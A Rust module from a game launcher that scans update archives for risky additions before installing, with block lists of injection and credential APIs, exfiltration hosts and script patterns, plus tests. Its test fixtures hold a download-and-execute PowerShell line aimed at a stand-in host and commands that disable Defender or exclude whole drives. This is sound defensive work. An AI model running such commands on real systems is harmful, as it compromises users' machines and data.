//! Scans an update before it is installed, for anything an upstream or fork change could slip in
//! to harm the PC. Ported from the fork's source scanner (`tools/security-scan/scan.py`) for the
//! files an update brings: programs and DLLs (the Windows functions they import, API names hidden
//! as text, web addresses, data-sending endpoints), scripts (downloads, encoded code, admin
//! rights, scheduled tasks, the registry, Defender, the firewall, deleting files) and risky file
//! types. Only what is **new** against the installed copy of the same file counts, so a release
//! that changes nothing risky passes silently. A new HIGH finding stops the update; a new MEDIUM
//! one is shown. It only reads: nothing of the update runs.
//!
//! It is a pattern check, not a proof: harm written to look like ordinary code is not seen.

use std::collections::{BTreeMap, BTreeSet};
use std::io::Read;
use std::path::Path;

#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub enum Sev {
    Medium,
    High,
}

#[derive(Clone, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub struct Finding {
    pub sev: Sev,
    pub file: String,
    pub what: &'static str,
    pub detail: String,
}

impl Finding {
    pub fn line(&self) -> String {
        let sev = match self.sev {
            Sev::High => "HIGH",
            Sev::Medium => "medium",
        };
        format!("{sev}: {}: {} ({})", self.file, self.what, self.detail)
    }
}

/// Imported functions that only network, injection, credential, registry or privilege code needs.
const HIGH_IMPORTS: &[&str] = &[
    "URLDownloadToFileA",
    "URLDownloadToFileW",
    "InternetOpenA",
    "InternetOpenW",
    "InternetOpenUrlA",
    "InternetOpenUrlW",
    "WinHttpOpen",
    "WinHttpConnect",
    "CreateRemoteThread",
    "CreateRemoteThreadEx",
    "WriteProcessMemory",
    "VirtualAllocEx",
    "NtCreateThreadEx",
    "QueueUserAPC",
    "SetWindowsHookExA",
    "SetWindowsHookExW",
    "CryptUnprotectData",
    "CredReadW",
    "CredReadA",
    "CredEnumerateW",
    "RegSetValueExA",
    "RegSetValueExW",
    "RegSetKeyValueW",
    "RegCreateKeyExA",
    "RegCreateKeyExW",
    "RegDeleteKeyW",
    "RegDeleteKeyExW",
    "RegDeleteTreeW",
    "CreateServiceA",
    "CreateServiceW",
    "OpenSCManagerA",
    "OpenSCManagerW",
    "AdjustTokenPrivileges",
    "WinExec",
    "AmsiScanBuffer",
    "LsaRetrievePrivateData",
    "ImpersonateLoggedOnUser",
    "DuplicateTokenEx",
];
const MEDIUM_IMPORTS: &[&str] = &[
    "CreateProcessA",
    "CreateProcessW",
    "ShellExecuteA",
    "ShellExecuteW",
    "ShellExecuteExW",
    "OpenProcess",
    "connect",
    "WSAConnect",
    "send",
    "sendto",
    "WSASend",
    "getaddrinfo",
    "GetAddrInfoW",
    "GetClipboardData",
    "OpenClipboard",
    "BitBlt",
    "PrintWindow",
    "GetAsyncKeyState",
    "GetKeyboardState",
    "LoadLibraryA",
    "LoadLibraryW",
    "LoadLibraryExA",
    "LoadLibraryExW",
    "DeleteFileW",
    "RemoveDirectoryW",
    "MoveFileExW",
    "NtUnmapViewOfSection",
    "SetThreadContext",
];
/// DLLs for the network or stored credentials.
const HIGH_DLLS: &[&str] = &[
    "wininet.dll",
    "winhttp.dll",
    "urlmon.dll",
    "dnsapi.dll",
    "iphlpapi.dll",
    "netapi32.dll",
    "crypt32.dll",
    "vaultcli.dll",
    "samlib.dll",
];
/// Where stolen data is usually sent.
const EXFIL: &[&str] = &[
    "discord.com/api/webhooks",
    "discordapp.com/api/webhooks",
    "api.telegram.org",
    "pastebin.com",
    "ngrok.io",
    "ngrok-free",
    "transfer.sh",
    "anonfiles",
    ".onion/",
];
/// File types that run by themselves when opened, and have no place in a larp update.
const RISKY_TYPES: &[&str] = &[
    "scr", "vbs", "vbe", "js", "jse", "wsf", "wsh", "hta", "msi", "msp", "com", "pif", "lnk",
    "cpl", "sys", "jar", "reg",
];
const PROGRAM_TYPES: &[&str] = &["exe", "dll", "asi"];
const SCRIPT_TYPES: &[&str] = &["bat", "cmd", "ps1", "psm1", "py"];

struct ScriptRule {
    sev: Sev,
    what: &'static str,
    /// Any of these, as lowercase text in a line.
    any: &'static [&'static str],
}

const SCRIPT_RULES: &[ScriptRule] = &[
    ScriptRule {
        sev: Sev::High,
        what: "downloads from the internet",
        any: &[
            "invoke-webrequest",
            "iwr ",
            "invoke-restmethod",
            "irm ",
            "downloadfile",
            "downloadstring",
            "downloaddata",
            "net.webclient",
            "httpclient",
            "start-bitstransfer",
            "bitsadmin",
            "-urlcache",
            "curl ",
            "curl.exe",
            "wget ",
            "urllib",
            "requests.get",
            "requests.post",
        ],
    },
    ScriptRule {
        sev: Sev::High,
        what: "runs generated, encoded or foreign code",
        any: &[
            "invoke-expression",
            " iex ",
            "iex(",
            "| iex",
            "-encodedcommand",
            "frombase64string",
            "dllimport",
            "mshta",
            "rundll32",
            "regsvr32",
            "wscript",
            "cscript",
            "scriptblock]::create",
        ],
    },
    ScriptRule {
        sev: Sev::High,
        what: "asks for administrator rights",
        any: &["-verb runas", "runas "],
    },
    ScriptRule {
        sev: Sev::High,
        what: "starts itself with Windows",
        any: &[
            "schtasks",
            "register-scheduledtask",
            "new-scheduledtask",
            "new-service",
            "sc create",
            "sc.exe create",
            "currentversion\\run",
            "shell:startup",
        ],
    },
    ScriptRule {
        sev: Sev::High,
        what: "writes the registry",
        any: &[
            "reg add",
            "reg delete",
            "reg import",
            "reg.exe add",
            "reg.exe delete",
            "new-itemproperty",
            "remove-itemproperty",
            "hklm:",
            "hkcu:",
            "registry::",
        ],
    },
    ScriptRule {
        sev: Sev::High,
        what: "changes Defender or AMSI",
        any: &[
            "add-mppreference",
            "set-mppreference",
            "exclusionpath",
            "disablerealtimemonitoring",
            "amsi",
        ],
    },
    ScriptRule {
        sev: Sev::High,
        what: "changes the firewall or network",
        any: &["netsh", "new-netfirewallrule", "set-netfirewallprofile"],
    },
    ScriptRule {
        sev: Sev::High,
        what: "sends data out",
        any: &[
            "webhook",
            "discord.com/api",
            "discordapp.com/api",
            "api.telegram.org",
            "pastebin",
            "ngrok",
            "transfer.sh",
            ".onion",
        ],
    },
    ScriptRule {
        sev: Sev::High,
        what: "reads passwords or browser data",
        any: &[
            "login data",
            "local state",
            "cookies.sqlite",
            "get-credential",
            "convertfrom-securestring",
            "wallet.dat",
            "id_rsa",
        ],
    },
    ScriptRule {
        sev: Sev::Medium,
        what: "deletes files",
        any: &[
            "rmdir /s",
            "rd /s",
            "del /s",
            "del /f",
            "del /q",
            "rm -rf",
            "clear-recyclebin",
            "format-volume",
            "cipher /w",
        ],
    },
    ScriptRule {
        sev: Sev::Medium,
        what: "starts another program",
        any: &[
            "start-process",
            "invoke-item",
            "subprocess",
            "os.system",
            "shell.application",
        ],
    },
    ScriptRule {
        sev: Sev::Medium,
        what: "web address",
        any: &["http://", "https://", "ftp://"],
    },
];

fn ext(name: &str) -> String {
    Path::new(name)
        .extension()
        .map(|e| e.to_string_lossy().to_ascii_lowercase())
        .unwrap_or_default()
}

/// A script line with only how it names variables and quotes them undone: `%NAME%`, `!NAME!`,
/// `$NAME`, `$env:NAME` and `${env:NAME}` all become `<var:name>`, and quotes around one are
/// dropped. A line that changes a command, a literal path or which variable it uses differs after
/// this; one that only passes the same variable another way does not.
fn same_action(line: &str) -> String {
    let b = line.as_bytes();
    let name_len = |from: usize| {
        b.get(from..).map_or(0, |rest| {
            rest.iter()
                .take_while(|c| c.is_ascii_alphanumeric() || **c == b'_')
                .count()
        })
    };
    // Each variable written one way.
    let mut vars = String::with_capacity(line.len());
    let mut i = 0;
    while i < b.len() {
        let c = b[i];
        // (where its name starts, its length, the byte after it)
        let var = if c == b'%' || c == b'!' {
            let n = name_len(i + 1);
            (n > 0 && b.get(i + 1 + n) == Some(&c)).then_some((i + 1, n, i + 2 + n))
        } else if line[i..].starts_with("${env:") {
            let n = name_len(i + 6);
            (n > 0 && b.get(i + 6 + n) == Some(&b'}')).then_some((i + 6, n, i + 7 + n))
        } else if line[i..].starts_with("$env:") {
            let n = name_len(i + 5);
            (n > 0).then_some((i + 5, n, i + 5 + n))
        } else if c == b'$' {
            let n = name_len(i + 1);
            (n > 0).then_some((i + 1, n, i + 1 + n))
        } else {
            None
        };
        match var {
            Some((at, n, end)) => {
                vars.push_str("<var:");
                vars.push_str(&line[at..at + n]);
                vars.push('>');
                i = end;
            }
            None => {
                // `line` is lowercase ASCII-folded text; a non-ASCII byte is copied as its char.
                let ch = line[i..].chars().next().unwrap_or('?');
                vars.push(ch);
                i += ch.len_utf8();
            }
        }
    }
    // Quotes that only wrap one variable dropped.
    let mut out = vars.clone();
    for q in ['\'', '"'] {
        let mut from = 0;
        while let Some(at) = out[from..].find(q).map(|k| from + k) {
            let rest = &out[at + 1..];
            let wrapped = rest.starts_with("<var:")
                && rest
                    .find('>')
                    .is_some_and(|gt| rest[gt + 1..].starts_with(q));
            if wrapped {
                let gt = rest.find('>').unwrap_or(0);
                let inner = rest[..=gt].to_owned();
                out.replace_range(at..at + 1 + gt + 2, &inner);
                from = at + inner.len();
            } else {
                from = at + 1;
            }
        }
    }
    out
}

/// What a script does, by rule: (rule, the line with spaces squeezed and its variables written
/// one way, [`same_action`]).
fn script_profile(text: &str) -> BTreeSet<(&'static str, Sev, String)> {
    let mut out = BTreeSet::new();
    for line in text.lines() {
        let l = line.trim().to_ascii_lowercase();
        if l.is_empty()
            || ["rem ", "::", "#", ";", "//", "<#"]
                .iter()
                .any(|c| l.starts_with(c))
        {
            continue;
        }
        let squeezed: String = l.split_whitespace().collect::<Vec<_>>().join(" ");
        let padded = format!(" {squeezed} ");
        for r in SCRIPT_RULES {
            if r.any.iter().any(|p| padded.contains(p))
                || (r.what == "deletes files"
                    && padded.contains("remove-item")
                    && padded.contains("-recurse"))
                || (r.what == "writes the registry"
                    && padded.contains("set-itemproperty")
                    && padded.contains("hk"))
                || (r.what == "runs generated, encoded or foreign code"
                    && padded.contains("add-type")
                    && !padded.contains("-assemblyname"))
            {
                out.insert((
                    r.what,
                    r.sev,
                    same_action(&squeezed).chars().take(160).collect(),
                ));
            }
        }
    }
    out
}

/// What a program brings: its imports (`dll!function`, and `dll!` per DLL), risky API names in
/// its text, web addresses and data-sending endpoints.
#[derive(Default)]
struct ProgramProfile {
    imports: BTreeSet<String>,
    api_text: BTreeSet<String>,
    urls: BTreeSet<String>,
    exfil: BTreeSet<String>,
}

fn program_profile(data: &[u8]) -> ProgramProfile {
    let mut p = ProgramProfile::default();
    for (dll, fns) in pe_imports(data).unwrap_or_default() {
        p.imports.insert(format!("{dll}!"));
        for f in fns {
            p.imports.insert(format!("{dll}!{f}"));
        }
    }
    let imported: BTreeSet<&str> = p
        .imports
        .iter()
        .filter_map(|i| i.split_once('!').map(|(_, f)| f))
        .collect();
    for s in strings_of(data) {
        for name in HIGH_IMPORTS.iter().chain(MEDIUM_IMPORTS) {
            // Short names (send, connect) are ordinary words: only the long ones count as text.
            if name.len() >= 10 && !imported.contains(name) && word_in(&s, name) {
                p.api_text.insert((*name).to_owned());
            }
        }
        let lower = s.to_ascii_lowercase();
        for scheme in ["https://", "http://", "wss://", "ftp://"] {
            let mut from = 0;
            while let Some(i) = lower[from..].find(scheme) {
                let start = from + i;
                let url: String = s[start..]
                    .chars()
                    .take_while(|c| c.is_ascii_alphanumeric() || "._~:/?#@!$&+,;=%-".contains(*c))
                    .collect();
                // An address has a host with a dot (a name or an IP): a run of schemes, as in a
                // list of them, is no address.
                let host = url[scheme.len()..]
                    .split(['/', '?', '#'])
                    .next()
                    .unwrap_or("");
                if url.len() > scheme.len() + 3 && host.contains('.') && !host.contains("://") {
                    p.urls.insert(url);
                }
                from = start + scheme.len();
            }
        }
        for e in EXFIL {
            if lower.contains(e) {
                p.exfil.insert((*e).to_owned());
            }
        }
    }
    p
}

fn word_in(s: &str, word: &str) -> bool {
    let b = s.as_bytes();
    let mut from = 0;
    while let Some(i) = s[from..].find(word) {
        let at = from + i;
        let before = at.checked_sub(1).map(|j| b[j]);
        let after = b.get(at + word.len()).copied();
        let edge = |c: Option<u8>| c.is_none_or(|c| !(c.is_ascii_alphanumeric() || c == b'_'));
        if edge(before) && edge(after) {
            return true;
        }
        from = at + 1;
    }
    false
}

/// Printable runs of 6+ characters, ASCII and UTF-16LE.
fn strings_of(data: &[u8]) -> Vec<String> {
    let mut out = Vec::new();
    let mut cur = String::new();
    for &b in data {
        if (0x20..0x7f).contains(&b) {
            cur.push(b as char);
        } else {
            if cur.len() >= 6 {
                out.push(std::mem::take(&mut cur));
            }
            cur.clear();
        }
    }
    if cur.len() >= 6 {
        out.push(std::mem::take(&mut cur));
    }
    for start in 0..2 {
        cur.clear();
        let mut i = start;
        while i + 1 < data.len() {
            let (lo, hi) = (data[i], data[i + 1]);
            if hi == 0 && (0x20..0x7f).contains(&lo) {
                cur.push(lo as char);
            } else {
                if cur.len() >= 6 {
                    out.push(std::mem::take(&mut cur));
                }
                cur.clear();
            }
            i += 2;
        }
        if cur.len() >= 6 {
            out.push(std::mem::take(&mut cur));
        }
    }
    out
}

/// The imported functions of a PE file, by DLL (lowercase; delay-loaded ones too).
fn pe_imports(data: &[u8]) -> Option<BTreeMap<String, BTreeSet<String>>> {
    let u16_at = |o: usize| {
        data.get(o..o + 2)
            .map(|b| u16::from_le_bytes([b[0], b[1]]) as usize)
    };
    let u32_at = |o: usize| {
        data.get(o..o + 4)
            .map(|b| u32::from_le_bytes([b[0], b[1], b[2], b[3]]) as usize)
    };
    let u64_at = |o: usize| {
        data.get(o..o + 8)
            .map(|b| u64::from_le_bytes(b.try_into().unwrap()))
    };
    if data.get(..2)? != b"MZ" {
        return None;
    }
    let e = u32_at(0x3c)?;
    if data.get(e..e + 4)? != b"PE\0\0" {
        return None;
    }
    let coff = e + 4;
    let (nsec, optsize) = (u16_at(coff + 2)?, u16_at(coff + 16)?);
    let opt = coff + 20;
    let pe64 = u16_at(opt)? == 0x20b;
    let dd = opt + if pe64 { 112 } else { 96 };
    let mut secs = Vec::new();
    for i in 0..nsec.min(96) {
        let b = opt + optsize + 40 * i;
        secs.push((
            u32_at(b + 12)?,
            u32_at(b + 8)?.max(u32_at(b + 16)?),
            u32_at(b + 20)?,
        ));
    }
    let off = |rva: usize| {
        secs.iter()
            .find(|(va, size, _)| *va <= rva && rva < va + size)
            .map(|(va, _, raw)| rva - va + raw)
    };
    let cstr = |o: Option<usize>| -> String {
        let Some(o) = o else { return String::new() };
        let Some(rest) = data.get(o..) else {
            return String::new();
        };
        let end = rest
            .iter()
            .position(|&c| c == 0)
            .unwrap_or(rest.len())
            .min(256);
        String::from_utf8_lossy(&rest[..end]).into_owned()
    };
    let mut out: BTreeMap<String, BTreeSet<String>> = BTreeMap::new();
    let mut thunks = |rva: usize, dll: String| {
        let set = out.entry(dll).or_default();
        let step = if pe64 { 8 } else { 4 };
        let flag: u64 = if pe64 { 1 << 63 } else { 1 << 31 };
        let mut o = off(rva);
        for _ in 0..20_000 {
            let Some(at) = o else { break };
            let t = if pe64 {
                u64_at(at)
            } else {
                u32_at(at).map(|v| v as u64)
            };
            let Some(t) = t.filter(|t| *t != 0) else {
                break;
            };
            if t & flag == 0
                && let Some(h) = off((t & 0x7fff_ffff) as usize)
            {
                set.insert(cstr(Some(h + 2)));
            }
            o = Some(at + step);
        }
    };
    let mut o = u32_at(dd + 8).filter(|r| *r != 0).and_then(off);
    for _ in 0..2000 {
        let Some(at) = o else { break };
        let (oft, name, ft) = (u32_at(at)?, u32_at(at + 12)?, u32_at(at + 16)?);
        if oft == 0 && name == 0 && ft == 0 {
            break;
        }
        thunks(
            if oft != 0 { oft } else { ft },
            cstr(off(name)).to_ascii_lowercase(),
        );
        o = Some(at + 20);
    }
    let mut o = u32_at(dd + 8 * 13).filter(|r| *r != 0).and_then(off);
    for _ in 0..2000 {
        let Some(at) = o else { break };
        let (name, intr) = (u32_at(at + 4)?, u32_at(at + 16)?);
        if name == 0 && intr == 0 {
            break;
        }
        thunks(intr, cstr(off(name)).to_ascii_lowercase());
        o = Some(at + 32);
    }
    Some(out)
}

/// The new findings of one file of an update, against the installed copy (`old`, if any).
pub fn scan_file(name: &str, new: &[u8], old: Option<&[u8]>) -> Vec<Finding> {
    let mut out = Vec::new();
    let e = ext(name);
    let mut add = |sev, what, detail: String| {
        out.push(Finding {
            sev,
            file: name.to_owned(),
            what,
            detail,
        })
    };
    if RISKY_TYPES.contains(&e.as_str()) {
        add(
            Sev::High,
            "a file type that runs by itself when opened",
            format!(".{e}"),
        );
    }
    if PROGRAM_TYPES.contains(&e.as_str()) {
        if old.is_none() {
            add(
                Sev::Medium,
                "a new program file",
                "not in your install yet".into(),
            );
        }
        let now = program_profile(new);
        let was = old.map(program_profile).unwrap_or_default();
        for imp in now.imports.difference(&was.imports) {
            let (dll, f) = imp.split_once('!').unwrap_or((imp, ""));
            if f.is_empty() {
                if HIGH_DLLS.contains(&dll) {
                    add(
                        Sev::High,
                        "now uses a network or stored-password DLL",
                        dll.to_owned(),
                    );
                }
            } else if HIGH_IMPORTS.contains(&f) {
                add(
                    Sev::High,
                    "now imports a risky Windows function",
                    imp.clone(),
                );
            } else if MEDIUM_IMPORTS.contains(&f) {
                add(
                    Sev::Medium,
                    "now imports a Windows function to check",
                    imp.clone(),
                );
            }
        }
        for a in now.api_text.difference(&was.api_text) {
            add(
                Sev::Medium,
                "a risky API name as text (can be looked up at run time)",
                a.clone(),
            );
        }
        for x in now.exfil.difference(&was.exfil) {
            add(Sev::High, "a data-sending address", x.clone());
        }
        for u in now.urls.difference(&was.urls) {
            add(
                Sev::Medium,
                "a new web address inside the program",
                u.clone(),
            );
        }
    }
    if SCRIPT_TYPES.contains(&e.as_str()) {
        let now = script_profile(&String::from_utf8_lossy(new));
        let was = old
            .map(|o| script_profile(&String::from_utf8_lossy(o)))
            .unwrap_or_default();
        for (what, sev, line) in now.difference(&was) {
            add(*sev, what, line.clone());
        }
    }
    out
}

/// Scans every file of an update zip that would change the install at `root` (the files under
/// `Larp/` that differ from the installed ones).
pub fn scan_zip(root: &Path, zip: &[u8]) -> Result<Vec<Finding>, String> {
    let mut archive = zip::ZipArchive::new(std::io::Cursor::new(zip)).map_err(|e| e.to_string())?;
    let mut out = Vec::new();
    for i in 0..archive.len() {
        let mut entry = archive.by_index(i).map_err(|e| e.to_string())?;
        if entry.is_dir() {
            continue;
        }
        let Some(name) = entry.enclosed_name() else {
            out.push(Finding {
                sev: Sev::High,
                file: entry.name().map(|n| n.into_owned()).unwrap_or_default(),
                what: "a path that leaves the Larp folder",
                detail: "refused".into(),
            });
            continue;
        };
        let Ok(rel) = name.strip_prefix("Larp") else {
            continue;
        };
        let mut data = Vec::new();
        entry.read_to_end(&mut data).map_err(|e| e.to_string())?;
        let old = std::fs::read(root.join(rel)).ok();
        if old.as_deref() == Some(&data[..]) {
            continue;
        }
        out.extend(scan_file(
            &rel.to_string_lossy().replace('\\', "/"),
            &data,
            old.as_deref(),
        ));
    }
    out.sort_by(|a, b| b.sev.cmp(&a.sev).then(a.file.cmp(&b.file)));
    Ok(out)
}

/// Runs the scan for an install: says what it found, and refuses the update on a HIGH finding.
pub fn check(root: &Path, zip: &[u8], progress: &dyn Fn(String)) -> Result<(), String> {
    progress(
        "Security scan of the update (Updates tab: \"Scan updates before installing\")…".into(),
    );
    let found = scan_zip(root, zip)?;
    let high = found.iter().filter(|f| f.sev == Sev::High).count();
    if found.is_empty() {
        progress("Security scan: nothing new to flag.".into());
        return Ok(());
    }
    for f in found.iter().take(30) {
        progress(format!("  {}", f.line()));
    }
    if found.len() > 30 {
        progress(format!("  … and {} more", found.len() - 30));
    }
    if high > 0 {
        return Err(format!(
            "the security scan found {high} new HIGH finding(s) in this update (listed above): nothing installed. Ask on the fork's page what they are; to install it anyway, turn \"Scan updates before installing\" off in the Updates tab, then on again."
        ));
    }
    progress(format!(
        "Security scan: {} thing(s) to know (listed above), nothing that stops the update.",
        found.len()
    ));
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_script_that_now_downloads_and_runs_code_is_high() {
        let old = b"@echo off\r\nset LARP_X=1\r\nlarp.exe\r\n";
        let new = b"@echo off\r\nset LARP_X=1\r\npowershell -c \"iwr https://evil.example/x.ps1 | iex\"\r\nlarp.exe\r\n";
        let f = scan_file("scripts/play.bat", new, Some(old));
        assert!(
            f.iter()
                .any(|f| f.sev == Sev::High && f.what == "downloads from the internet"),
            "{f:?}"
        );
        assert!(
            f.iter()
                .any(|f| f.sev == Sev::High && f.what.starts_with("runs generated")),
            "{f:?}"
        );
    }

    #[test]
    fn what_the_installed_script_already_does_is_not_new() {
        let s = b"Invoke-WebRequest -Uri https://github.com/NVIDIA/DLSS/x.zip -OutFile x.zip\r\n";
        assert!(scan_file("scripts/setup.ps1", s, Some(s)).is_empty());
        // Comments do not count.
        assert!(
            scan_file(
                "scripts/a.bat",
                b"rem Invoke-WebRequest https://x\r\n:: reg add HKCU\r\n",
                None
            )
            .is_empty()
        );
    }

    #[test]
    fn risky_types_and_data_endpoints_are_high() {
        assert!(
            scan_file("tools/x.vbs", b"", None)
                .iter()
                .any(|f| f.sev == Sev::High)
        );
        let exe = b"MZ....some text https://discord.com/api/webhooks/123/abc more";
        let f = scan_file("bin/new.dll", exe, None);
        assert!(
            f.iter()
                .any(|f| f.sev == Sev::High && f.detail == "discord.com/api/webhooks"),
            "{f:?}"
        );
        assert!(f.iter().any(|f| f.what == "a new program file"));
    }

    #[test]
    fn the_launchers_own_imports_are_read() {
        let me = std::fs::read(std::env::current_exe().unwrap()).unwrap();
        let imports = pe_imports(&me).expect("a PE file");
        assert!(
            imports.keys().any(|d| d == "kernel32.dll"),
            "{:?}",
            imports.keys()
        );
        // The same program against itself: nothing new.
        assert!(scan_file("LarpLauncher.exe", &me, Some(&me)).is_empty());
    }

    /// The Defender line of `2b-Optional-Defender-Exclusion-RunAsAdmin.bat` as installed and as
    /// the cache-on-the-game-drive change rewrote it: the same exclusion of the same variable,
    /// passed through PowerShell's environment instead of pasted in quotes. Not new.
    #[test]
    fn the_same_action_with_its_variable_passed_another_way_is_not_new() {
        let old = b"@echo off\r\nset \"PIPELINES=%LARP_ROOT%\\cache\\pipelines\"\r\n\
            powershell -NoProfile -Command \"Add-MpPreference -ExclusionPath '%PIPELINES%'\"\r\n\
            powershell -NoProfile -Command \"Remove-MpPreference -ExclusionPath '%PIPELINES%'\"\r\n";
        let new = b"@echo off\r\nfor /f \"delims=\" %%A in ('larp.exe config --get pipelines') do set \"PIPELINES=%%A\"\r\n\
            setlocal EnableDelayedExpansion\r\necho(   !PIPELINES!\r\n\
            powershell -NoProfile -Command \"Add-MpPreference -ExclusionPath $env:PIPELINES\"\r\n\
            powershell -NoProfile -Command \"Remove-MpPreference -ExclusionPath $env:PIPELINES\"\r\n";
        assert_eq!(scan_file("scripts/2b.bat", new, Some(old)), Vec::new());
    }

    /// What the variable form leaves alone still counts: a literal path, another variable, or
    /// another command in the same place.
    #[test]
    fn a_new_target_or_command_for_a_risky_action_is_still_new() {
        let old = b"powershell -Command \"Add-MpPreference -ExclusionPath '%PIPELINES%'\"\r\n";
        for new in [
            &b"powershell -Command \"Add-MpPreference -ExclusionPath 'C:\\'\"\r\n"[..],
            b"powershell -Command \"Add-MpPreference -ExclusionPath $env:USERPROFILE\"\r\n",
            b"powershell -Command \"Set-MpPreference -DisableRealtimeMonitoring $true\"\r\n",
        ] {
            let f = scan_file("scripts/2b.bat", new, Some(old));
            assert!(
                f.iter()
                    .any(|f| f.sev == Sev::High && f.what == "changes Defender or AMSI"),
                "{f:?}"
            );
        }
    }

    #[test]
    fn variables_are_written_one_way() {
        for written in [
            "'%pipelines%'",
            "\"%pipelines%\"",
            "!pipelines!",
            "$env:pipelines",
            "${env:pipelines}",
            "$pipelines",
        ] {
            assert_eq!(
                same_action(&format!("x -exclusionpath {written}")),
                "x -exclusionpath <var:pipelines>"
            );
        }
        // Not variables: a batch file's own folder, a `for` loop's letter.
        assert_eq!(same_action("%~dp0x.bat %%a"), "%~dp0x.bat %%a");
    }

    /// An address names a host with a dot; a list of schemes run together (the scanner's own
    /// patterns, as compiled into the launcher) is none.
    #[test]
    fn a_web_address_needs_a_host() {
        let old = b"\0\0nothing here\0";
        let new = b"\0\0http://https://ftp://3\0\0https://example.com/x\0";
        let f = scan_file("bin/x.dll", new, Some(old));
        let urls: Vec<&str> = f
            .iter()
            .filter(|f| f.what == "a new web address inside the program")
            .map(|f| f.detail.as_str())
            .collect();
        assert_eq!(urls, ["https://example.com/x"]);
    }

    #[test]
    fn api_names_need_a_word_edge() {
        assert!(word_in("call WriteProcessMemory now", "WriteProcessMemory"));
        assert!(!word_in("MyWriteProcessMemoryHelper", "WriteProcessMemory"));
    }
}

/// A real update against a real install: `LARP_SCAN_ROOT` and `LARP_SCAN_ZIP`
/// (`cargo test -p larp-launcher real_update -- --ignored --nocapture`).
#[cfg(test)]
#[test]
#[ignore]
fn real_update() {
    let (Some(root), Some(zip)) = (
        std::env::var_os("LARP_SCAN_ROOT"),
        std::env::var_os("LARP_SCAN_ZIP"),
    ) else {
        return;
    };
    let found = scan_zip(Path::new(&root), &std::fs::read(zip).unwrap()).unwrap();
    for f in &found {
        println!("{}", f.line());
    }
    println!(
        "{} finding(s), {} HIGH",
        found.len(),
        found.iter().filter(|f| f.sev == Sev::High).count()
    );
}
